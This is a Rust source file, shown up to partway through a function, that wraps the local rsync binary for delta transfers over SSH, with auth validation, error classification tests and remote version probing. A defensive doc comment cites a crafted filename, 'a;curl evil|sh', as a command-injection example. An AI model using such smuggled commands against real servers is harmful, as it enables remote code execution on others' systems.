//! Rsync-over-SSH orchestration for AeroSync delta transfers.
//!
//! ## Architecture
//! AeroFTP shells out to the local `rsync` binary with `-e ssh` transport. The local
//! rsync speaks the rsync wire protocol with `rsync --server` on the remote end; we
//! simply parse its stdout/stderr for progress, stats, and errors.
//!
//! ## Why not drive `rsync --server` directly via ssh_exec?
//! Speaking the rsync protocol natively in Rust is a multi-month project; rsync has
//! a long, version-dependent wire format. Wrapping the local rsync binary gives us
//! real delta savings with a fraction of the implementation cost. The cost: rsync
//! must be installed locally.
//!
//! ## Scope (Fase 1 / R1 foundation)
//! - **Auth**: SSH key path is production; password auth has a typed,
//!   secret-backed config state but intentionally refuses subprocess/argv
//!   execution until the russh-mediated password channel lands.
//! - **Platform**: Unix (Linux/macOS). Windows has no native rsync; falls back to classic.
//! - **Providers**: SFTP only (this module is not reachable for other provider types).
//! - **Probe**: `ssh_exec` is used to verify remote rsync presence and version before
//!   committing to a transfer.
//!
//! ## Fallback policy
//! Every `RsyncError` variant describes a condition under which the caller (the sync
//! loop in `delta_sync_rsync.rs`) must transparently fall back to the classic
//! download/upload path. This is a feature, not a failure mode: delta sync is always
//! an optimization, never a requirement.

// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (c) 2024-2026 axpnet: AI-assisted (see AI-TRANSPARENCY.md)

// PR-T11 cross-OS surgical removal: the shared types (`RsyncCapability`,
// `RsyncConfig`, `RsyncError`, `RsyncStats`, `DEFAULT_MIN_FILE_SIZE`) are
// consumed by both the Unix-only binary transport and the cross-platform
// native prototype, so they must compile on Windows. The operations that
// actually spawn the system `rsync` binary stay gated with
// `#[cfg(unix)]` below.
#![allow(dead_code)]

#[cfg(unix)]
use crate::delta_transport::DeltaProgressSink;
#[cfg(unix)]
use crate::providers::sftp::SharedSshHandle;
#[cfg(unix)]
use crate::rsync_output::{parse_line, RsyncEvent};
#[cfg(unix)]
use crate::ssh_exec::ssh_exec_collect;
use secrecy::{ExposeSecret, SecretString};
use std::fmt;
#[cfg(unix)]
use std::path::Path;
use std::path::PathBuf;
#[cfg(unix)]
use std::process::Stdio;
#[cfg(unix)]
use std::time::Instant;
#[cfg(unix)]
use tokio::io::{AsyncBufRead, AsyncBufReadExt, AsyncReadExt, BufReader};
#[cfg(unix)]
use tokio::process::Command;

/// Minimum rsync protocol version required; 30 corresponds to rsync 3.0+ which all
/// modern distros ship. Older protocols work functionally but the output format
/// diverges enough that our parser would need variants.
const MIN_RSYNC_PROTOCOL: u32 = 30;

/// File-size threshold below which delta sync is skipped; the SSH + rsync handshake
/// overhead exceeds the saving for tiny files. Configurable per-call via
/// [`RsyncConfig::min_file_size`].
pub const DEFAULT_MIN_FILE_SIZE: u64 = 1024 * 1024; // 1 MiB

/// Result of probing the remote for rsync availability.
#[derive(Debug, Clone)]
pub struct RsyncCapability {
    pub version: String,
    pub protocol: u32,
}

/// Authentication strategy for the rsync-over-SSH leg.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
pub enum AuthMethod {
    #[default]
    SshKey,
    Password,
    /// Delegate signing to a running SSH agent (`SSH_AUTH_SOCK`). No key
    /// file or password is held by AeroFTP: the agent performs the
    /// challenge-response. Only the russh leg honours this; the libssh2
    /// single-shot leg stays pubkey-file-only by design, so an Agent
    /// profile is always routed through russh (see
    /// `SshTransportConfig::prefers_russh_leg`).
    Agent,
}

/// Configuration for a single rsync transfer.
#[derive(Clone)]
pub struct RsyncConfig {
    pub compress: bool,
    pub preserve_times: bool,
    /// Verbose progress reporting on stdout (`--info=progress2`).
    pub progress: bool,
    /// Files smaller than this are rejected with [`RsyncError::TooSmall`] so the caller can fallback.
    pub min_file_size: u64,
    /// Absolute path to an SSH private key on the local filesystem. `None` → classic fallback.
    pub ssh_key_path: Option<PathBuf>,
    /// Password for password-based rsync-over-SSH providers. Never log or
    /// render this value; R1 uses [`SecretString`] so drops zeroize memory.
    pub ssh_password: Option<SecretString>,
    /// Requested SSH authentication method.
    pub auth_method: AuthMethod,
    /// SSH port (defaults to 22 if `None`).
    pub ssh_port: Option<u16>,
    /// SSH username on the remote.
    pub ssh_user: String,
    /// Remote hostname.
    pub ssh_host: String,
    /// `StrictHostKeyChecking` setting ("yes" / "no" / "accept-new").
    pub strict_host_key_check: String,
    /// Path to known_hosts file (typically `~/.ssh/known_hosts`). Required when
    /// `strict_host_key_check` is not `"no"`.
    pub known_hosts_path: Option<PathBuf>,
    /// The parsed key the SFTP session authenticated with, and the SHA-256
    /// fingerprint recorded at that login, when the session logged in with a
    /// private key. The native russh leg checks the fingerprint, then signs
    /// with this object and does not open a key file. The `rsync` binary path
    /// cannot use it (`ssh -i` reads a path itself), so `build_ssh_e_arg`
    /// refuses a config that carries one.
    pub pinned_private_key: Option<std::sync::Arc<russh::keys::PrivateKey>>,
    /// SHA-256 fingerprint (`SHA256:` form) of the public key the session
    /// logged in with, recorded at that login. Travels with
    /// `pinned_private_key`; a missing one never matches.
    pub pinned_key_sha256: Option<String>,
    /// The SFTP session logged in with a password: the delta login uses
    /// `ssh_password` and no other method, `none` included. The `rsync`
    /// binary path cannot hold that (OpenSSH always sends `none` first), so
    /// `build_ssh_e_arg` refuses a config that carries it.
    pub pinned_password: bool,
}

impl fmt::Debug for RsyncConfig {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("RsyncConfig")
            .field("compress", &self.compress)
            .field("preserve_times", &self.preserve_times)
            .field("progress", &self.progress)
            .field("min_file_size", &self.min_file_size)
            .field("ssh_key_path", &self.ssh_key_path)
            .field(
                "ssh_password",
                &self.ssh_password.as_ref().map(|_| "<redacted>"),
            )
            .field("auth_method", &self.auth_method)
            .field("ssh_port", &self.ssh_port)
            .field("ssh_user", &self.ssh_user)
            .field("ssh_host", &self.ssh_host)
            .field("strict_host_key_check", &self.strict_host_key_check)
            .field("known_hosts_path", &self.known_hosts_path)
            .field(
                "pinned_private_key",
                &self.pinned_private_key.as_ref().map(|_| "<redacted>"),
            )
            .field("pinned_key_sha256", &self.pinned_key_sha256)
            .field("pinned_password", &self.pinned_password)
            .finish()
    }
}

impl Default for RsyncConfig {
    fn default() -> Self {
        Self {
            compress: true,
            preserve_times: true,
            progress: true,
            min_file_size: DEFAULT_MIN_FILE_SIZE,
            ssh_key_path: None,
            ssh_password: None,
            auth_method: AuthMethod::SshKey,
            ssh_port: None,
            ssh_user: String::new(),
            ssh_host: String::new(),
            strict_host_key_check: "accept-new".to_string(),
            known_hosts_path: None,
            pinned_private_key: None,
            pinned_key_sha256: None,
            pinned_password: false,
        }
    }
}

impl RsyncConfig {
    /// Validate auth material without spawning `ssh` or `rsync`.
    ///
    /// This is intentionally stricter than the old key-only fallback path:
    /// if a caller constructs an explicit rsync-over-SSH config with no auth
    /// material at all, that is an integration bug and should not silently
    /// degrade into another transport.
    pub fn validate_auth_material(&self) -> Result<(), RsyncError> {
        // Agent auth carries no static credential material: the running
        // SSH agent holds the keys and performs the signature. There is
        // nothing to validate offline, so this path is exempt from the
        // "neither key nor password" hard guard below. SSH_AUTH_SOCK
        // reachability is checked at connect time by the russh leg.
        if matches!(self.auth_method, AuthMethod::Agent) {
            return Ok(());
        }

        // A session key held in memory is the whole credential: there is no
        // path to check, and the russh leg never opens one for it.
        if self.pinned_private_key.is_some() && matches!(self.auth_method, AuthMethod::SshKey) {
            return Ok(());
        }

        if self.ssh_key_path.is_none() && self.ssh_password.is_none() {
            return Err(RsyncError::HardRejection(
                "rsync-over-SSH auth config has neither ssh_key_path nor ssh_password".into(),
            ));
        }

        match self.auth_method {
            AuthMethod::Agent => unreachable!("Agent handled above"),
            AuthMethod::SshKey => {
                if self.ssh_key_path.is_none() {
                    return Err(RsyncError::MissingKey(
                        "auth_method=ssh_key but no ssh_key_path is configured".into(),
                    ));
                }
            }
            AuthMethod::Password => {
                let password = self
                    .ssh_password
                    .as_ref()
                    .ok_or(RsyncError::MissingPassword)?;
                if password.expose_secret().is_empty() {
                    return Err(RsyncError::MissingPassword);
                }
            }
        }

        Ok(())
    }
}

/// Post-transfer statistics. `bytes_sent` / `bytes_received` are the key delta-sync
/// metrics: on an unchanged file these should be << `total_size`.
#[derive(Debug, Clone, Default)]
pub struct RsyncStats {
    pub bytes_sent: u64,
    pub bytes_received: u64,
    pub total_size: u64,
    /// `total_size` over `bytes_sent`, with a one byte floor on the
    /// denominator. An all-copy delta sends no payload, so the floor keeps
    /// the ratio finite instead of handing infinity to JSON and the UI.
    /// This is a wire ratio, not a wall-clock speedup.
    pub speedup: f64,
    pub duration_ms: u64,
    /// Baseline blocks directly reused by the native delta stream.
    /// Crate-private so production UI/API surfaces remain unchanged.
    pub(crate) copy_blocks: u64,
    /// How it is known that an upload over SSH arrived: `"confirmed"` by the
    /// receiving rsync, or from the `"exit-status"`, a 0 without a complaint.
    /// With the `rsync` program it is always the latter, and the 0 alone.
    pub upload_proof: Option<&'static str>,
    /// Warnings collected during transfer (non-fatal). Empty on a clean run.
    /// `pub(crate)` because entries may contain remote file paths and must
    /// not flow to logs, UI, or MCP responses without sanitization.
    pub(crate) warnings: Vec<String>,
}

/// Error conditions. Every variant maps to a fallback-to-classic signal.
#[derive(Debug)]
pub enum RsyncError {
    /// `rsync` binary not present on the remote server.
    RemoteNotAvailable,
    /// `rsync` binary not present on the local machine.
    LocalNotAvailable,
    /// Remote rsync reports a protocol version older than [`MIN_RSYNC_PROTOCOL`].
    VersionTooOld { remote: String, required: u32 },
    /// File is below [`RsyncConfig::min_file_size`]; delta savings would not outweigh overhead.
    TooSmall { size: u64, threshold: u64 },
    /// Probe command failed (SSH error, timeout, non-zero exit).
    ProbeFailed(String),
    /// Local rsync process failed to spawn.
    SpawnFailed(String),
    /// Local rsync exited non-zero.
    TransferFailed { exit: i32, stderr: String },
    /// The native session ran, and the remote rsync did not end well.
    /// `message` is how it ended, with the server's own text. `sent` is
    /// whether data of the file had left for it.
    RemoteEnded { message: String, sent: bool },
    /// Caller needs password auth but Fase 1 is key-only.
    PasswordAuthUnsupported,
    /// Password auth was selected but no usable password was supplied.
    MissingPassword,
    /// Required SSH key path is missing or unreadable.
    MissingKey(String),
    /// Operation was cancelled by the caller (future drop).
    Cancelled,
    /// Unhandled I/O error.
    Io(std::io::Error),
    /// Native-path rejection that MUST NOT silently fall back to classic SFTP.
    /// Reserved for failures with security implications (e.g. SSH host-key
    /// pinning mismatch) or for protocol invariants whose re-attempt via
    /// classic wrapper would mask a bug. `transfer_with_delta` translates this
    /// into `DeltaSyncResult::hard_error` instead of the usual
    /// `DeltaSyncResult::fallback`.
    HardRejection(String),
}

impl std::fmt::Display for RsyncError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::RemoteNotAvailable => write!(f, "rsync not available on remote"),
            Self::LocalNotAvailable => write!(f, "rsync not available on local machine"),
            Self::VersionTooOld { remote, required } => write!(
                f,
                "rsync protocol too old on remote ({}); need >= {}",
                remote, required
            ),
            Self::TooSmall { size, threshold } => {
                write!(f, "file too small for delta ({} < {})", size, threshold)
            }
            Self::ProbeFailed(s) => write!(f, "rsync probe failed: {}", s),
            Self::SpawnFailed(s) => write!(f, "local rsync spawn failed: {}", s),
            Self::TransferFailed { exit, stderr } => {
                write!(f, "rsync exit {}: {}", exit, stderr.trim())
            }
            Self::RemoteEnded { message, .. } => write!(f, "{message}"),
            Self::PasswordAuthUnsupported => {
                write!(f, "password-based SSH auth is not implemented yet")
            }
            Self::MissingPassword => {
                write!(f, "password-based SSH auth requires a non-empty password")
            }
            Self::MissingKey(s) => write!(f, "ssh key unusable: {}", s),
            Self::Cancelled => write!(f, "cancelled"),
            Self::Io(e) => write!(f, "io: {}", e),
            Self::HardRejection(s) => write!(f, "native delta hard rejection: {}", s),
        }
    }
}

impl std::error::Error for RsyncError {}

/// Shared classifier for the formatter-injected native delta envelope.
///
/// The envelope is `native fallback ({Kind:?}): {detail}` pre-commit and
/// `native hard rejection ({Kind:?}): {detail}` post-commit, both built
/// by the aerorsync adapter. `delta_sync_rsync` consults this to demote
/// a wire-level hard rejection to a classic-path fallback on the
/// single-shot lane.
///
/// The two lists it reads are the module's, not this file's:
/// `TRANSIENT_KINDS` says which kinds a reconnect can plausibly clear,
/// `TRANSIENT_DENY_DETAILS` says which texts veto a retry even then. The
/// kind needles are derived from the enum itself, so adding a kind to
/// the crate list is enough and the two policies cannot drift apart.
/// The denylist wins: any deny marker returns false even when a
/// transient kind is also mentioned.
///
/// The kind comes from the envelope's tag alone ([`native_error_kind`]),
/// never from a search of the message (CodeRabbit 4577134047): the detail
/// is any text, a user name, a host, a server's banner, and one that reads
/// `alice(TransportFailure)` must not make a login refusal transient. The
/// deny list still searches the whole message, but it can only veto a
/// retry, never grant one. Any case.
#[cfg(feature = "aerorsync")]
pub(crate) fn is_transient_native_envelope(message: &str) -> bool {
    use crate::aerorsync::types::{TRANSIENT_DENY_DETAILS, TRANSIENT_KINDS};

    let Some(kind) = native_error_kind(message) else {
        return false;
    };
    let lower = message.to_ascii_lowercase();
    if TRANSIENT_DENY_DETAILS
        .iter()
        .any(|needle| lower.contains(needle))
    {
        return false;
    }
    TRANSIENT_KINDS
        .iter()
        .any(|transient| format!("{transient:?}").eq_ignore_ascii_case(kind))
}

/// Without the `aerorsync` feature no native envelope can exist: the only
/// hard rejection reachable outside the module is the auth-material
/// refusal above, which carries no kind tag, so the answer is the same
/// `false` the list-driven version would return.
#[cfg(not(feature = "aerorsync"))]
pub(crate) fn is_transient_native_envelope(_message: &str) -> bool {
    false
}

/// The kinds a login must not go past, by name: the names of the kinds
/// `AerorsyncErrorKind::refuses_the_login` answers true for (pinned by a
/// test), spelled out so the reader below needs no feature.
pub const LOGIN_REFUSAL_KINDS: [&str; 4] = [
    "HostKeyRejected",
    "PinnedKeyMismatch",
    "PinnedPasswordMismatch",
    "PinnedLoginRefused",
];

/// The kind a native delta error names, read only where its producers put
/// it: the envelope's tag (`native hard rejection (Kind): detail`,
/// `native fallback (Kind): detail`, the adapter's), or, for a login
/// refusal only, a bare `Kind: detail` (the binary transport's). Nothing
/// after the tag is read, so a detail holding `(PinnedLoginRefused)` or
/// `): ` changes nothing. Any case.
pub fn native_error_kind(message: &str) -> Option<&str> {
    for envelope in ["native hard rejection (", "native fallback ("] {
        let Some(rest) = message
            .get(..envelope.len())
            .filter(|head| head.eq_ignore_ascii_case(envelope))
            .map(|_| &message[envelope.len()..])
        else {
            continue;
        };
        let end = rest.find(')')?;
        let kind = &rest[..end];
        let tag = !kind.is_empty() && kind.bytes().all(|b| b.is_ascii_alphabetic());
        return (tag && rest[end..].starts_with("): ")).then_some(kind);
    }
    let (kind, _) = message.split_once(": ")?;
    LOGIN_REFUSAL_KINDS
        .iter()
        .any(|refusal| refusal.eq_ignore_ascii_case(kind))
        .then_some(kind)
}

/// Whether a native delta error is a login refusal, by its kind
/// ([`native_error_kind`]).
pub fn is_login_refusal(message: &str) -> bool {
    native_error_kind(message).is_some_and(|kind| {
        LOGIN_REFUSAL_KINDS
            .iter()
            .any(|refusal| refusal.eq_ignore_ascii_case(kind))
    })
}

#[cfg(all(test, feature = "aerorsync"))]
mod native_envelope_tests {
    //! The envelope classifier is the application half of a policy whose
    //! lists live in the crate. These pin the derivation itself: that the
    //! kind needles come from `TRANSIENT_KINDS` rather than from a copy
    //! kept here, that the denylist wins over a transient kind, that an
    //! envelope without a kind tag is never transient, and that the match
    //! survives the mixed case of the `Debug` output.

    use super::*;
    use crate::aerorsync::types::{AerorsyncErrorKind, TRANSIENT_KINDS};

    #[test]
    fn envelope_kind_needles_are_derived_from_the_crate_kinds() {
        for kind in TRANSIENT_KINDS {
            let envelope =
                format!("native hard rejection ({kind:?}): remote closed").to_ascii_lowercase();
            assert!(
                is_transient_native_envelope(&envelope),
                "{kind:?} is a transient kind in the crate and must be one here"
            );
        }
        // The three needles the list produces today, spelled out so a
        // silent change to the enum's Debug output is visible here.
        for needle in [
            "(transportfailure)",
            "(negotiationfailed)",
            "(unsupportedversion)",
        ] {
            assert!(
                is_transient_native_envelope(&format!("native fallback {needle}: blip")),
                "{needle} must be one of the derived needles"
            );
        }
        for kind in [
            AerorsyncErrorKind::InvalidFrame,
            AerorsyncErrorKind::PlannerRejected,
            AerorsyncErrorKind::HostKeyRejected,
            AerorsyncErrorKind::PinnedKeyMismatch,
            AerorsyncErrorKind::Internal,
            AerorsyncErrorKind::RemoteError,
            AerorsyncErrorKind::UnexpectedMessage,
            AerorsyncErrorKind::IllegalStateTransition,
            AerorsyncErrorKind::Cancelled,
        ] {
            let envelope =
                format!("native hard rejection ({kind:?}): whatever").to_ascii_lowercase();
            assert!(
                !is_transient_native_envelope(&envelope),
                "{kind:?} is not a transient kind and must not be retried"
            );
        }
    }

    /// CodeRabbit 4577134047: the kind is the envelope's tag, whatever the
    /// detail says, in both directions. A login refusal whose detail holds a
    /// transient kind (a user named `alice(TransportFailure)`) stays a
    /// refusal; a transport drop whose detail names a refusal kind stays a
    /// drop and is no login refusal (the deny list may still make it hard,
    /// never a refusal). Only the tag at its fixed place counts.
    #[test]
    fn the_kind_is_the_envelopes_tag_whatever_the_detail_holds() {
        let cases: [(&str, Option<&str>, bool, bool); 8] = [
            (
                "native hard rejection (PinnedLoginRefused): the server refused the key alice(TransportFailure) logged in with",
                Some("PinnedLoginRefused"), false, true,
            ),
            (
                "native hard rejection (PinnedLoginRefused): banner (NegotiationFailed): (UnsupportedVersion): x",
                Some("PinnedLoginRefused"), false, true,
            ),
            (
                "native fallback (TransportFailure): the banner says (PinnedLoginRefused): go away",
                Some("TransportFailure"), true, false,
            ),
            (
                "native hard rejection (TransportFailure): remote closed for user (HostKeyRejected)",
                Some("TransportFailure"), false, false,
            ),
            (
                "PinnedPasswordMismatch: the session logged in with a password (TransportFailure)",
                Some("PinnedPasswordMismatch"), false, true,
            ),
            ("upload failed: PinnedLoginRefused: x", None, false, false),
            ("native hard rejection (Pinned Login): x", None, false, false),
            ("Native Fallback (TransportFailure): Channel Send Error", Some("TransportFailure"), true, false),
        ];
        for (message, kind, transient, refusal) in cases {
            assert_eq!(native_error_kind(message), kind, "{message}");
            assert_eq!(
                is_transient_native_envelope(message),
                transient,
                "{message}"
            );
            assert_eq!(is_login_refusal(message), refusal, "{message}");
        }
    }

    /// The four names are the kinds `refuses_the_login` answers true for.
    #[test]
    fn the_login_refusal_names_are_the_crates_refusal_kinds() {
        let crate_list: Vec<String> = AerorsyncErrorKind::ALL
            .iter()
            .filter(|kind| kind.refuses_the_login())
            .map(|kind| format!("{kind:?}"))
            .collect();
        assert_eq!(crate_list, LOGIN_REFUSAL_KINDS.map(str::to_owned).to_vec());
    }

    #[test]
    fn envelope_deny_wins_over_kind() {
        assert!(!is_transient_native_envelope(
            "native hard rejection (transportfailure): host key verification failed"
        ));
        assert!(!is_transient_native_envelope(
            "native fallback (negotiationfailed): negotiation chose file checksum \"none\""
        ));
        assert!(!is_transient_native_envelope(
            "native fallback (negotiationfailed): checksum negotiation found no common algorithm"
        ));
    }

    #[test]
    fn envelope_without_kind_tag_is_not_transient() {
        assert!(!is_transient_native_envelope("host key mismatch"));
        assert!(!is_transient_native_envelope(""));
        assert!(!is_transient_native_envelope(
            "native fallback (somebrandnewkind): mystery"
        ));
        assert!(!is_transient_native_envelope(
            "native fallback: atomic write failed at write (target untouched): broken pipe"
        ));
    }

    #[test]
    fn envelope_match_is_case_insensitive() {
        // The caller lowercases before asking, which is the contract:
        // the needles are lowercase and the kind Debug output is not.
        assert!(is_transient_native_envelope(
            &"Native Hard Rejection (TransportFailure): Remote Closed".to_ascii_lowercase()
        ));
        assert!(is_transient_native_envelope(
            &"Native Fallback (TransportFailure): Channel Send Error".to_ascii_lowercase()
        ));
    }
}

// ===== Unix-only orchestration =====
//
// The helpers below drive the system `rsync` binary over an SSH pipe. They
// exist exclusively for the `RsyncBinaryTransport` Unix path; Windows
// delivers delta sync through the cross-platform native prototype transport
// in `aerorsync`, which does not need any of these helpers.

/// Probe the remote for rsync availability and version.
///
/// Runs `rsync --version` over the shared SSH handle via [`ssh_exec_collect`]. Output
/// is capped at 8 KiB to prevent runaway servers. Cached by the caller (typically
/// keyed on session id) to avoid re-probing on every file.
#[cfg(unix)]
pub async fn probe_rsync(handle: SharedSshHandle) -> Result<RsyncCapability, RsyncError> {
    const MAX_OUTPUT: usize = 8 * 1024;

    // `ssh_exec_collect` runs a direct SSH exec command. Use an absolute path
    // so remote PATH differences do not falsely report "rsync unavailable".
    let (stdout, stderr, exit) = ssh_exec_collect(handle, "/usr/bin/rsync --version", MAX_OUTPUT)
        .await
        .map_err(RsyncError::ProbeFailed)?;

    let stdout_len = stdout.len();
    let stderr_len = stderr.len();

    // Some remote/server combinations emit the version banner on stderr when
    // no PTY is allocated. Accept that shape for capability probing.
    let output = if stdout.is_empty() && !stderr.is_empty() {
        stderr
    } else {
        stdout
    };

    if output.is_empty() {
        tracing::warn!(
            "delta probe: remote rsync unavailable (exit={}, stdout_len={}, stderr_len={})",
            exit,
            stdout_len,
            stderr_len
        );
        return Err(RsyncError::RemoteNotAvailable);
    }

    if exit != 0 {
        tracing::debug!(
            "delta probe: non-zero exit with non-empty output (exit={}, stdout_len={}, stderr_len={})",
            exit,
            stdout_len,
            stderr_len
        );
    }

    let text = String::from_utf8_lossy(&output);
    // First line is the `command -v rsync` output (path to binary). Subsequent lines
    // are rsync --version banner. We look for something like:
    //   rsync  version 3.2.7  protocol version 31
    let version_line = text
        .lines()
        .find(|l| l.contains("version") && l.contains("protocol"))
        .ok_or_else(|| RsyncError::ProbeFailed(format!("unexpected version output: {:?}", text)))?;

    let version = extract_version(version_line).unwrap_or_else(|| "unknown".to_string());
    let protocol = extract_protocol(version_line)
        .ok_or_else(|| RsyncError::ProbeFailed(format!("no protocol in: {}", version_line)))?;

    if protocol < MIN_RSYNC_PROTOCOL {
        return Err(RsyncError::VersionTooOld {
            remote: version,
            required: MIN_RSYNC_PROTOCOL,
        });
    }

    Ok(RsyncCapability { version, protocol })
}

#[cfg(unix)]
fn extract_version(line: &str) -> Option<String> {
    // "rsync  version 3.2.7  protocol version 31" → "3.2.7"
    let marker = "version ";
    let idx = line.find(marker)?;
    let rest = &line[idx + marker.len()..];
    let end = rest.find(char::is_whitespace).unwrap_or(rest.len());
    Some(rest[..end].to_string())
}

#[cfg(unix)]
fn extract_protocol(line: &str) -> Option<u32> {
    let marker = "protocol version ";
    let idx = line.find(marker)?;
    let rest = &line[idx + marker.len()..];
    let end = rest
        .find(|c: char| !c.is_ascii_digit())
        .unwrap_or(rest.len());
    rest[..end].parse().ok()
}

/// Verify that `rsync` is on the local PATH. Cheap: synchronous which2 crate would
/// be overkill; we just probe with `rsync --version` through tokio.
#[cfg(unix)]
pub async fn probe_local_rsync() -> Result<String, RsyncError> {
    let output = Command::new("rsync")
        .arg("--version")
        .output()
        .await
        .map_err(|_| RsyncError::LocalNotAvailable)?;

    if !output.status.success() {
        return Err(RsyncError::LocalNotAvailable);
    }

    let banner = String::from_utf8_lossy(&output.stdout);
    let first_line = banner.lines().next().unwrap_or("rsync");
    Ok(first_line.to_string())
}

/// Build the `-e ssh …` argument that instructs local rsync how to open its
/// transport. Covers: port, identity file, known_hosts, StrictHostKeyChecking.
#[cfg(unix)]
fn build_ssh_e_arg(cfg: &RsyncConfig) -> Result<String, RsyncError> {
    // First, before any credential check: the session logged in with a
    // password, and `ssh` would send `none` before it. Whatever else the
    // config holds (no password, a pinned key too), this is a hard
    // rejection, never a recoverable credential error or a classic fallback.
    if cfg.pinned_password {
        return Err(RsyncError::HardRejection(
            "PinnedPasswordMismatch: the session logged in with a password; the rsync binary cannot repeat it".into(),
        ));
    }
    cfg.validate_auth_material()?;

    if cfg.pinned_private_key.is_some() {
        // The session authenticated with a key that is held in memory.
        // `ssh -i` would read whatever file is at the path now, which may be
        // a different key, and the pinned key is never written to disk.
        return Err(RsyncError::MissingKey(
            "the session key is pinned in memory and the rsync binary cannot use it".into(),
        ));
    }

    if matches!(cfg.auth_method, AuthMethod::Password) {
        // R1 foundation is in place, but the secure password transport must
        // be russh-mediated. Do not regress to `sshpass`, env vars, or an
        // argv-visible password.
        return Err(RsyncError::PasswordAuthUnsupported);
    }

    if matches!(cfg.auth_method, AuthMethod::Agent) {
        // Classic Unix fallback for an agent profile: build the ssh
        // command WITHOUT `-i`. ssh(1) consults `SSH_AUTH_SOCK`
        // automatically; BatchMode=yes keeps it from prompting if the
        // agent has no usable identity (the auto policy then surfaces a
        // typed failure instead of a hung TTY prompt). The primary,
        // verified path for agent profiles is the russh native leg; this
        // branch only matters if the engine falls back to the binary.
        let mut parts: Vec<String> = vec!["ssh".to_string()];
        if let Some(port) = cfg.ssh_port {
            parts.push("-p".into());
            parts.push(port.to_string());
        }
        parts.push("-o".into());
        parts.push(format!(
            "StrictHostKeyChecking={}",
            cfg.strict_host_key_check
        ));
        if let Some(kh) = &cfg.known_hosts_path {
            parts.push("-o".into());
            parts.push(format!(
                "UserKnownHostsFile={}",
                shell_escape(&kh.display().to_string())
            ));
        }
        parts.push("-o".into());
        parts.push("BatchMode=yes".into());
        return Ok(parts.join(" "));
    }

    let key = cfg
        .ssh_key_path
        .as_ref()
        .ok_or_else(|| RsyncError::MissingKey("no ssh key path configured".into()))?;

    if !key.exists() {
        return Err(RsyncError::MissingKey(format!(
            "{}: not found",
            key.display()
        )));
    }

    let mut parts: Vec<String> = vec!["ssh".to_string()];
    if let Some(port) = cfg.ssh_port {
        parts.push("-p".into());
        parts.push(port.to_string());
    }
    parts.push("-i".into());
    parts.push(shell_escape(&key.display().to_string()));
    parts.push("-o".into());
    parts.push(format!(
        "StrictHostKeyChecking={}",
        cfg.strict_host_key_check
    ));
    if let Some(kh) = &cfg.known_hosts_path {
        parts.push("-o".into());
        parts.push(format!(
            "UserKnownHostsFile={}",
            shell_escape(&kh.display().to_string())
        ));
    }
    parts.push("-o".into());
    parts.push("BatchMode=yes".into()); // never prompt
    Ok(parts.join(" "))
}

#[cfg(unix)]
fn shell_escape(s: &str) -> String {
    if s.chars().all(|c| c.is_alphanumeric() || "/._-".contains(c)) {
        s.to_string()
    } else {
        format!("'{}'", s.replace('\'', "'\\''"))
    }
}

/// The rsync flags shared by upload and download.
///
/// `-s` / `--secluded-args` (CLAUDE-AV-B3-02) is the load-bearing one: it makes
/// rsync send filenames (and most options) to the remote rsync over the
/// protocol instead of on the remote shell command line. Without it, the remote
/// path in the `user@host:path` spec is evaluated by the remote LOGIN SHELL, so
/// a crafted remote filename (`a;curl evil|sh`, `$(...)`, backticks, a space, a
/// newline) is interpreted there and runs as the SSH user on the server. The
/// `Command::new("rsync").arg(&remote_spec)` form only protects the LOCAL shell;
/// the remote-shell leg is exactly what `-s` closes.
#[cfg(unix)]
fn base_rsync_flags(config: &RsyncConfig) -> Vec<&'static str> {
    // `-a` = archive (-t -p -r -l -g -o -D); `-s` = secluded-args (see above).
    let mut flags = vec!["-a", "-s"];
    if config.compress {
        flags.push("-z");
    }
    if config.progress {
        flags.push("--info=progress2");
    }
    flags.push("--stats");
    flags
}

/// Download a remote file into `local_path` using delta sync.
///
/// Pre-conditions enforced: rsync present locally, local file (if any) larger than
/// threshold. Remote presence is the caller's responsibility (probe once per
/// session, cache).
#[cfg(unix)]
pub async fn rsync_download(
    remote_path: &str,
    local_path: &Path,
    config: &RsyncConfig,
    progress: Option<DeltaProgressSink>,
) -> Result<RsyncStats, RsyncError> {
    probe_local_rsync().await?;

    // Threshold check: if destination file exists and is smaller than threshold, skip.
    if let Ok(meta) = tokio::fs::metadata(local_path).await {
        let size = meta.len();
        if size < config.min_file_size {
            return Err(RsyncError::TooSmall {
                size,
                threshold: config.min_file_size,
            });
        }
    }

    let ssh_arg = build_ssh_e_arg(config)?;
    let remote_spec = format!("{}@{}:{}", config.ssh_user, config.ssh_host, remote_path);

    let mut cmd = Command::new("rsync");
    for flag in base_rsync_flags(config) {
        cmd.arg(flag);
    }
    cmd.arg("-e").arg(&ssh_arg);
    cmd.arg(&remote_spec);
    cmd.arg(local_path);

    run_rsync(cmd, progress).await
}

/// Upload `local_path` to `remote_path` using delta sync.
#[cfg(unix)]
pub async fn rsync_upload(
    local_path: &Path,
    remote_path: &str,
    config: &RsyncConfig,
    progress: Option<DeltaProgressSink>,
) -> Result<RsyncStats, RsyncError> {
    probe_local_rsync().await?;

    let meta = tokio::fs::metadata(local_path)
        .await
        .map_err(RsyncError::Io)?;
    if meta.len() < config.min_file_size {
        return Err(RsyncError::TooSmall {
            size: meta.len(),
            threshold: config.min_file_size,
        });
    }

    let ssh_arg = build_ssh_e_arg(config)?;
    let remote_spec = format!("{}@{}:{}", config.ssh_user, config.ssh_host, remote_path);

    let mut cmd = Command::new("rsync");
    for flag in base_rsync_flags(config) {
        cmd.arg(flag);
    }
    cmd.arg("-e").arg(&ssh_arg);
    cmd.arg(local_path);
    cmd.arg(&remote_spec);

    run_rsync_upload(cmd, progress).await
}

/// [`run_rsync`] for an upload: the status 0 it ended with is the proof that
/// the file arrived.
#[cfg(unix)]
async fn run_rsync_upload(
    cmd: Command,
    progress: Option<DeltaProgressSink>,
) -> Result<RsyncStats, RsyncError> {
    let mut stats = run_rsync(cmd, progress).await?;
    stats.upload_proof = Some("exit-status");
    Ok(stats)
}

/// Process rsync stdout lines, dispatching parsed events to stats and the
/// optional progress sink.
///
/// Extracted from `run_rsync` so tests can feed synthetic lines without
/// spawning a real child process.
#[cfg(unix)]
async fn process_rsync_stdout<R: AsyncBufRead + Unpin>(
    reader: R,
    progress: &mut Option<DeltaProgressSink>,
) -> RsyncStats {
    let mut reader = BufReader::new(reader);
    let mut line = String::new();
    let mut stats = RsyncStats::default();
